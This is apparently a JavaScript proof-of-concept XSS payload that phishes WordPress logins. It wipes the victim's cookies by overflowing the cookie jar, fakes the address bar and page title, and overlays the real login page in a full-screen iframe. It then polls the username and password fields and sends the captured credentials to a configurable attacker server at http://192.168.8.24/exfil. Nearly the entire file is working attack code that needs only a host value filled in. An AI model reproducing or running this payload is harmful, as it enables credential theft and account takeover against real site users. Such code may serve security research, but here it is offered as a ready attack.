function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  // CLEAR COOKIE JAR - DISCONNECTS VICTIM USER FROM WEB APPLICATION (IF AUTHENTICATED; CLIENT-SIDE ONLY)
  cookieJarOverflow();
  displayLogMsg('WORDPRESS SESSION COOKIE NAME (TO MONITOR): ' + wordpressSessionCookieName);
  return;
}
function cookieJarOverflow() {
  const cookieJarLimit = 400;        // ADJUST, IF REQUIRED
  const cookieNameBase = 'cookie';   // ADJUST, IF REQUIRED
  let cookiePostfixValid = '=a;';
  const cookiePostfixInvalid = '=a; expires=Thu, 01 Jan 1970 00:00:01 GMT;';
  if (location.protocol == 'https:') {
    cookiePostfixValid += ' Secure;';
  }
  function fillCookieJar(inputCookieJarLimit, inputCookiePostfix) {
    for(let index=0; index<inputCookieJarLimit; index++) {
      document.cookie = cookieNameBase + index + inputCookiePostfix;
    }
  }
  fillCookieJar(cookieJarLimit, cookiePostfixValid);
  fillCookieJar(cookieJarLimit, cookiePostfixInvalid);
  displayLogMsg('COOKIE JAR EMPTIED => GAINED UNAUTHENTICATED CONTEXT');
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET LOGIN PAGE TITLE
  getUriTitle(wordpressUriPathLogin)
    .then(result => {
      wordpressUriLoginTitle = result;
      displayLogMsg('LOGIN PAGE TITLE: ' + wordpressUriLoginTitle);
    })
    .then(result => {
      // SET WINDOW ADDRESS BAR TO LOGIN PAGE URI
      window.history.replaceState(null, null, wordpressUriLogin);
      displayLogMsg('SET WINDOW ADDRESS BAR TO LOGIN PAGE URI');
      // SET WINDOW TITLE TO LOGIN PAGE TITLE
      window.top.document.title = wordpressUriLoginTitle;
      displayLogMsg('SET WINDOW TITLE TO LOGIN PAGE TITLE');
      // LOAD LOGIN PAGE IN FULL SCREEN IFRAME
      addIframeToCurrPage();
    });
}
async function getUriTitle(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text())
    .then(body => new DOMParser().parseFromString(body, 'text/html').title);
}
function addIframeToCurrPage() {
  const ifr = document.createElement('iframe');
  ifr.id = ifrId;
  ifr.setAttribute('src', wordpressUriLogin);
  ifr.style.position = 'fixed';
  ifr.style.left = '0px';
  ifr.style.top = '0px';
  ifr.style.width = '100%';
  ifr.style.height = '100%';
  ifr.style.border = '0';
  document.body.appendChild(ifr);
  displayLogMsg('CURRENT PAGE LAID OVER WITH LOGIN PAGE VIA IFRAME');
  // ADD EVENTLISTENER
  //   TRIGGER ONCE IFRAME FULLY LOADED
  ifr.addEventListener('load', () => {
    // [CASE] IFRAME DOCUMENT EXISTS
    if (ifr.contentDocument) {
      const iframeCurrentUri = ifr.contentWindow.location.href;
      // SET PARENT WINDOW ADDRESS BAR TO CURRENT URI OF IFRAME
      window.history.replaceState(null, null, iframeCurrentUri);
      displayLogMsg('PARENT WINDOW - CONTENT UPDATE - URI: ' + iframeCurrentUri);
      // SET PARENT WINDOW TITLE TO CURRENT TITLE OF IFRAME
      getUriTitle(iframeCurrentUri)
        .then(result => {
          window.top.document.title = result;
          displayLogMsg('PARENT WINDOW - CONTENT UPDATE - TITLE: ' + result);
        });
      // [CASE] INTERVAL MONITOR EXISTS
      if (intervalMonitor) {
        // STOP INTERVAL FROM REPEATING
        clearInterval(intervalMonitor);
        intervalMonitor = null;
        displayLogMsg('MONITORING USER ACTIVITY - STOP (UNAUTHENTICATED/AUTHENTICATED)');
      }
      // [CASE] USER IS NOT LOGGED IN
      if (!isUserLoggedIn) {
        // [CASE] POST-AUTHENTICATION HTTPONLY SESSION COOKIE CREATED (I.E. USER JUST SUCCESSFULLY LOGGED IN)
        if (doesHttpOnlyCookieExist(wordpressSessionCookieName)) {
          // SET USER STATUS TO LOGGED IN
          isUserLoggedIn = true;
          displayLogMsg('USER SUCCESSFULLY LOGGED IN');
          // EXFILTRATE CREDENTIALS
          exfilCreds();
        }
        // [CASE] CURRENT URI OF IFRAME IS LOGIN PAGE
        if (iframeCurrentUri.split('?')[0] == wordpressUriLogin) {
          displayLogMsg('USER IS NOT LOGGED IN AND CURRENT URI OF IFRAME IS LOGIN PAGE');
          // KEEP MONITORING USER LOGIN INPUT ACTIVITY
          displayLogMsg('MONITOR USER ACTIVITY - START (UNAUTHENTICATED)');
          intervalMonitor = setInterval(() => {
            // GET HTML CONTENT OF IFRAME
            let ifrHtml = ifr.contentDocument;
            // [CASE] HTML OF IFRAME EXISTS (I.E. PAGE SUCCESSFULLY LOADED IN WEB BROWSER WITHIN IFRAME)
            if (ifrHtml) {
              getLoginCreds(ifrHtml);
            }
          }, 100);
        }
      }
      // [CASE] USER IS LOGGED IN
      else {
        displayLogMsg('USER IS LOGGED IN');
        // KEEP MONITORING USER LOGOUT ACTIVITY
        displayLogMsg('MONITOR USER ACTIVITY - START (AUTHENTICATED)');
        intervalMonitor = setInterval(() => {
          // [CASE] USER IS LOGGED IN AND POST-AUTHENTICATION HTTPONLY SESSION COOKIE DELETED/DOES NOT EXIST (I.E. USER JUST SUCCESSFULLY LOGGED OUT)
          if ((isUserLoggedIn) && (!doesHttpOnlyCookieExist(wordpressSessionCookieName))) {
            // SET USER STATUS TO LOGGED OUT
            isUserLoggedIn = false;
            displayLogMsg('USER SUCCESSFULLY LOGGED OUT');
          }
        }, 100);
      }
    }
  });
}
function doesHttpOnlyCookieExist(inputCookieName) {
  var currentDateTime = new Date();
  // COOKIE VALID FOR ONE MINUTE
  currentDateTime.setTime((currentDateTime.getTime() + 60000));
  const cookieExpiry = 'expires=' + currentDateTime.toUTCString();
  document.cookie = inputCookieName + '=test123; path=/;' + cookieExpiry;
  const cookieExists = (document.cookie.indexOf(inputCookieName + '=') == -1);
  // [CASE] COOKIE DOES NOT EXIST => COOKIE WAS CREATED => REMOVE CREATED COOKIE
  if (!cookieExists) {
    document.cookie = inputCookieName + '=test123; path=/; expires=Thu, 01 Jan 1970 00:00:01 GMT;';
  }
  return cookieExists;
}
async function getLoginCreds(inputIfrHtml) {
  // [CASE] HTML ELEMENTS WITH USERNAME AND PASSWORD FIELDS EXIST IN IFRAME
  if ((inputIfrHtml.getElementById(usernameElementId)) && (inputIfrHtml.getElementById(passwordElementId))) {
    // GET STOLEN USERNAME
    stolenUsername = inputIfrHtml.getElementById(usernameElementId).value;
    // GET STOLEN PASSWORD
    stolenPassword = inputIfrHtml.getElementById(passwordElementId).value;
  }
  return;
}
async function exfilCreds() {
  displayLogMsg('EXFILTRATING CREDENTIALS: ' + stolenUsername + ':' + stolenPassword);
  await getUri(attVpsExfilCreds + '?user=' + encodeURIComponent(btoa(stolenUsername)) + '&pass=' + encodeURIComponent(btoa(stolenPassword)));
}
async function getUri(inputUri) {
  return await fetch(inputUri, { cache: 'no-store' }, { mode: 'no-cors' });
}
!function(n){"use strict";function d(n,t){var r=(65535&n)+(65535&t);return(n>>16)+(t>>16)+(r>>16)<<16|65535&r}function f(n,t,r,e,o,u){return d((u=d(d(t,n),d(e,u)))<<o|u>>>32-o,r)}function l(n,t,r,e,o,u,c){return f(t&r|~t&e,n,t,o,u,c)}function g(n,t,r,e,o,u,c){return f(t&e|r&~e,n,t,o,u,c)}function v(n,t,r,e,o,u,c){return f(t^r^e,n,t,o,u,c)}function m(n,t,r,e,o,u,c){return f(r^(t|~e),n,t,o,u,c)}function c(n,t){var r,e,o,u;n[t>>5]|=128<<t%32,n[14+(t+64>>>9<<4)]=t;for(var c=1732584193,f=-271733879,i=-1732584194,a=271733878,h=0;h<n.length;h+=16)c=l(r=c,e=f,o=i,u=a,n[h],7,-680876936),a=l(a,c,f,i,n[h+1],12,-389564586),i=l(i,a,c,f,n[h+2],17,606105819),f=l(f,i,a,c,n[h+3],22,-1044525330),c=l(c,f,i,a,n[h+4],7,-176418897),a=l(a,c,f,i,n[h+5],12,1200080426),i=l(i,a,c,f,n[h+6],17,-1473231341),f=l(f,i,a,c,n[h+7],22,-45705983),c=l(c,f,i,a,n[h+8],7,1770035416),a=l(a,c,f,i,n[h+9],12,-1958414417),i=l(i,a,c,f,n[h+10],17,-42063),f=l(f,i,a,c,n[h+11],22,-1990404162),c=l(c,f,i,a,n[h+12],7,1804603682),a=l(a,c,f,i,n[h+13],12,-40341101),i=l(i,a,c,f,n[h+14],17,-1502002290),c=g(c,f=l(f,i,a,c,n[h+15],22,1236535329),i,a,n[h+1],5,-165796510),a=g(a,c,f,i,n[h+6],9,-1069501632),i=g(i,a,c,f,n[h+11],14,643717713),f=g(f,i,a,c,n[h],20,-373897302),c=g(c,f,i,a,n[h+5],5,-701558691),a=g(a,c,f,i,n[h+10],9,38016083),i=g(i,a,c,f,n[h+15],14,-660478335),f=g(f,i,a,c,n[h+4],20,-405537848),c=g(c,f,i,a,n[h+9],5,568446438),a=g(a,c,f,i,n[h+14],9,-1019803690),i=g(i,a,c,f,n[h+3],14,-187363961),f=g(f,i,a,c,n[h+8],20,1163531501),c=g(c,f,i,a,n[h+13],5,-1444681467),a=g(a,c,f,i,n[h+2],9,-51403784),i=g(i,a,c,f,n[h+7],14,1735328473),c=v(c,f=g(f,i,a,c,n[h+12],20,-1926607734),i,a,n[h+5],4,-378558),a=v(a,c,f,i,n[h+8],11,-2022574463),i=v(i,a,c,f,n[h+11],16,1839030562),f=v(f,i,a,c,n[h+14],23,-35309556),c=v(c,f,i,a,n[h+1],4,-1530992060),a=v(a,c,f,i,n[h+4],11,1272893353),i=v(i,a,c,f,n[h+7],16,-155497632),f=v(f,i,a,c,n[h+10],23,-1094730640),c=v(c,f,i,a,n[h+13],4,681279174),a=v(a,c,f,i,n[h],11,-358537222),i=v(i,a,c,f,n[h+3],16,-722521979),f=v(f,i,a,c,n[h+6],23,76029189),c=v(c,f,i,a,n[h+9],4,-640364487),a=v(a,c,f,i,n[h+12],11,-421815835),i=v(i,a,c,f,n[h+15],16,530742520),c=m(c,f=v(f,i,a,c,n[h+2],23,-995338651),i,a,n[h],6,-198630844),a=m(a,c,f,i,n[h+7],10,1126891415),i=m(i,a,c,f,n[h+14],15,-1416354905),f=m(f,i,a,c,n[h+5],21,-57434055),c=m(c,f,i,a,n[h+12],6,1700485571),a=m(a,c,f,i,n[h+3],10,-1894986606),i=m(i,a,c,f,n[h+10],15,-1051523),f=m(f,i,a,c,n[h+1],21,-2054922799),c=m(c,f,i,a,n[h+8],6,1873313359),a=m(a,c,f,i,n[h+15],10,-30611744),i=m(i,a,c,f,n[h+6],15,-1560198380),f=m(f,i,a,c,n[h+13],21,1309151649),c=m(c,f,i,a,n[h+4],6,-145523070),a=m(a,c,f,i,n[h+11],10,-1120210379),i=m(i,a,c,f,n[h+2],15,718787259),f=m(f,i,a,c,n[h+9],21,-343485551),c=d(c,r),f=d(f,e),i=d(i,o),a=d(a,u);return[c,f,i,a]}function i(n){for(var t="",r=32*n.length,e=0;e<r;e+=8)t+=String.fromCharCode(n[e>>5]>>>e%32&255);return t}function a(n){var t=[];for(t[(n.length>>2)-1]=void 0,e=0;e<t.length;e+=1)t[e]=0;for(var r=8*n.length,e=0;e<r;e+=8)t[e>>5]|=(255&n.charCodeAt(e/8))<<e%32;return t}function e(n){for(var t,r="0123456789abcdef",e="",o=0;o<n.length;o+=1)t=n.charCodeAt(o),e+=r.charAt(t>>>4&15)+r.charAt(15&t);return e}function r(n){return unescape(encodeURIComponent(n))}function o(n){return i(c(a(n=r(n)),8*n.length))}function u(n,t){return function(n,t){var r,e=a(n),o=[],u=[];for(o[15]=u[15]=void 0,16<e.length&&(e=c(e,8*n.length)),r=0;r<16;r+=1)o[r]=909522486^e[r],u[r]=1549556828^e[r];return t=c(o.concat(a(t)),512+8*t.length),i(c(u.concat(t),640))}(r(n),r(t))}function t(n,t,r){return t?r?u(t,n):e(u(t,n)):r?o(n):e(o(n))}"function"==typeof define&&define.amd?define(function(){return t}):"object"==typeof module&&module.exports?module.exports=t:n.md5=t}(this);
// HARDCODED VALUES
const attVpsExfilCreds = 'http://192.168.8.24/exfil';   // !!! CHANGE THIS !!!
const wordpressUriPathWebRoot = '/';                    // !!! CHANGE THIS !!!
const wordpressUriPathLogin = wordpressUriPathWebRoot + 'wp-login.php';
const wordpressUriLogin = window.location.protocol + '//' + window.location.hostname + wordpressUriPathLogin;
//   https://github.com/WordPress/WordPress/blob/master/wp-includes/default-constants.php#L290
//   https://github.com/WordPress/WordPress/blob/master/wp-includes/default-constants.php#L249-L252
//     https://github.com/blueimp/JavaScript-MD5/
const wordpressSessionCookieName = 'wordpress_logged_in_' + md5(window.location.protocol + '//' + window.location.hostname);
let wordpressUriLoginTitle = '';
const ifrId = 'loginifr';
let usernameElementId = 'user_login';
let passwordElementId = 'user_pass';
let stolenUsername = '';
let stolenPassword = '';
let isUserLoggedIn = false;
let intervalMonitor = null;
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
